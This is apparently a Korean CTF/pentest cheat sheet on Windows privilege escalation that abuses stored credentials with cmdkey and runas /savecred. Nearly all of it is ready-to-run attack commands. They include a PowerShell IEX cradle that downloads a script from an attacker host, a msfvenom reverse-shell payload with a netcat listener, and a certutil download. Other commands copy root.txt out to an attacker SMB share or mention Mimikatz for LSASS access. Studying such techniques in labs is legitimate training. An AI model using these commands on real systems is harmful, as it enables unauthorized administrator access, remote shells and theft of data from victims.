# Saved Credentials Runas

# 윈도우 권한상승 — 저장된 자격증명 악용 (runas /savecred)

Windows 자격증명 관리자에 저장된 자격증명을 이용해 현재 패스워드를 모르는 상태에서 다른 계정으로 명령을 실행한다. 주로 낮은 권한의 계정으로 쉘을 획득한 뒤 Administrator 자격증명이 저장되어 있는 경우 권한 상승에 활용한다.

---

## 저장된 자격증명 확인

```bash
:: 저장된 자격증명 목록 확인
:: Target에 도메인\Administrator 또는 로컬 Administrator가 있으면 악용 가능
cmdkey /list
```

출력 예시:

```
Currently stored credentials:

    Target: TERMSRV/192.168.1.1
    Type: Generic
    User: Administrator

    Target: MicrosoftAccount:target=SSO_POP_Device
    Type: Generic
    User: ...
```

---

## runas /savecred 로 명령 실행

저장된 자격증명이 있으면 패스워드 없이 해당 계정으로 명령을 실행할 수 있다.

```bash
:: 저장된 Administrator 자격증명으로 명령 실행
:: /savecred: 자격증명 관리자에 저장된 자격증명 사용
:: /user: 실행할 계정 지정
runas /savecred /user:Administrator "cmd.exe"

:: 리버스 쉘 실행
runas /savecred /user:Administrator "C:\Temp\shell.exe"

:: PowerShell로 리버스 쉘
runas /savecred /user:Administrator "powershell -c IEX(New-Object Net.WebClient).DownloadString('http://<칼리IP>/shell.ps1')"

:: 도메인 계정으로 실행
runas /savecred /user:<도메인>\Administrator "cmd.exe"  # ← 수정
```
## runas로 연 CMD에서 계정과 권한 확인

저장된 자격증명으로 다른 계정의 CMD를 연다.

```cmd
runas /savecred /user:<컴퓨터이름>\<사용자이름> cmd
```

새 CMD에서 다음을 확인한다.

```cmd
whoami
cmdkey /list
whoami /groups
whoami /priv | findstr /i SeDebugPrivilege
```

- `whoami`: 새 CMD가 **어느 계정**으로 실행 중인지 확인한다.
- `cmdkey /list`: **그 계정에 저장된 자격증명**을 확인한다. `Target`은 사용 대상, `User`는 저장된 계정이다. 비밀번호는 표시하지 않는다.
- `whoami /groups`: `BUILTIN\Administrators`를 찾는다. `Group used for deny only`이면 **이 CMD에서는 관리자 그룹 권한이 제한된 상태**다. 관리자 CMD라면 `High Mandatory Level`도 확인할 수 있다.
- `whoami /priv | findstr /i SeDebugPrivilege`: LSASS 접근에 필요한 권한이 현재 CMD에 있는지 확인한다. `Disabled`로 표시되어도 권한 자체는 있으며, Mimikatz의 `privilege::debug`로 활성화할 수 있다.

**새 CMD 또는 PowerShell 열기**

아래 명령은 모두 현재 CMD에서 실행한다.

```cmd
REM 현재 CMD와 같은 권한의 새 PowerShell
start powershell.exe

REM UAC 확인을 거쳐 관리자 CMD 요청
powershell.exe -NoProfile -Command "Start-Process cmd.exe -Verb RunAs"

REM UAC 확인을 거쳐 관리자 PowerShell 요청
powershell.exe -NoProfile -Command "Start-Process powershell.exe -Verb RunAs"
```

`start powershell.exe`는 권한을 올리지 않는다. `-Verb RunAs`를 사용한 두 명령은 UAC 확인 창을 띄우며, 승인 또는 관리자 자격증명이 필요할 수 있다.

**msconfig에서 관리자 CMD 열기**

관리자 그룹에 속하지만 현재 CMD가 UAC로 제한된 경우 `msconfig`를 실행한다.

```cmd
msconfig
```

열린 창에서 **Tools → Command Prompt → Launch**를 눌러 새 CMD를 연다. 새 CMD에서 `whoami /groups`를 다시 실행해 `Administrators` 그룹이 활성화되고 `High Mandatory Level`인지 확인한다. `Launch` 횟수로 권한이 올라가는 것이 아니라, 새 CMD를 실행한 `msconfig`의 권한을 이어받는 것이다.
## root.txt / flag 직접 읽기

```bash
:: 관리자 권한 파일 직접 읽기
runas /savecred /user:Administrator "cmd.exe /c type C:\Users\Administrator\Desktop\root.txt > C:\Temp\out.txt"
type C:\Temp\out.txt

:: 또는 칼리로 바로 전송
runas /savecred /user:Administrator "cmd.exe /c type C:\Users\Administrator\Desktop\root.txt > \\<칼리IP>\share\root.txt"
```

---

## 리버스 쉘 페이로드 준비 (칼리)

```bash
# msfvenom으로 실행 파일 생성
msfvenom -p windows/x64/shell_reverse_tcp \
  LHOST=<칼리IP> LPORT=4444 \
  -f exe -o shell.exe

# 칼리에서 HTTP 서버 열기
python3 -m http.server 80

# 리스너 열기
nc -lvnp 4444
```

```bash
:: Windows에서 페이로드 다운로드
certutil -urlcache -split -f http://<칼리IP>/shell.exe C:\Temp\shell.exe

:: runas /savecred로 실행
runas /savecred /user:Administrator "C:\Temp\shell.exe"
```

---

## 흐름

```
cmdkey /list → Administrator 자격증명 확인
  → runas /savecred /user:Administrator "명령어"
  → 페이로드 실행 또는 flag 직접 읽기
```
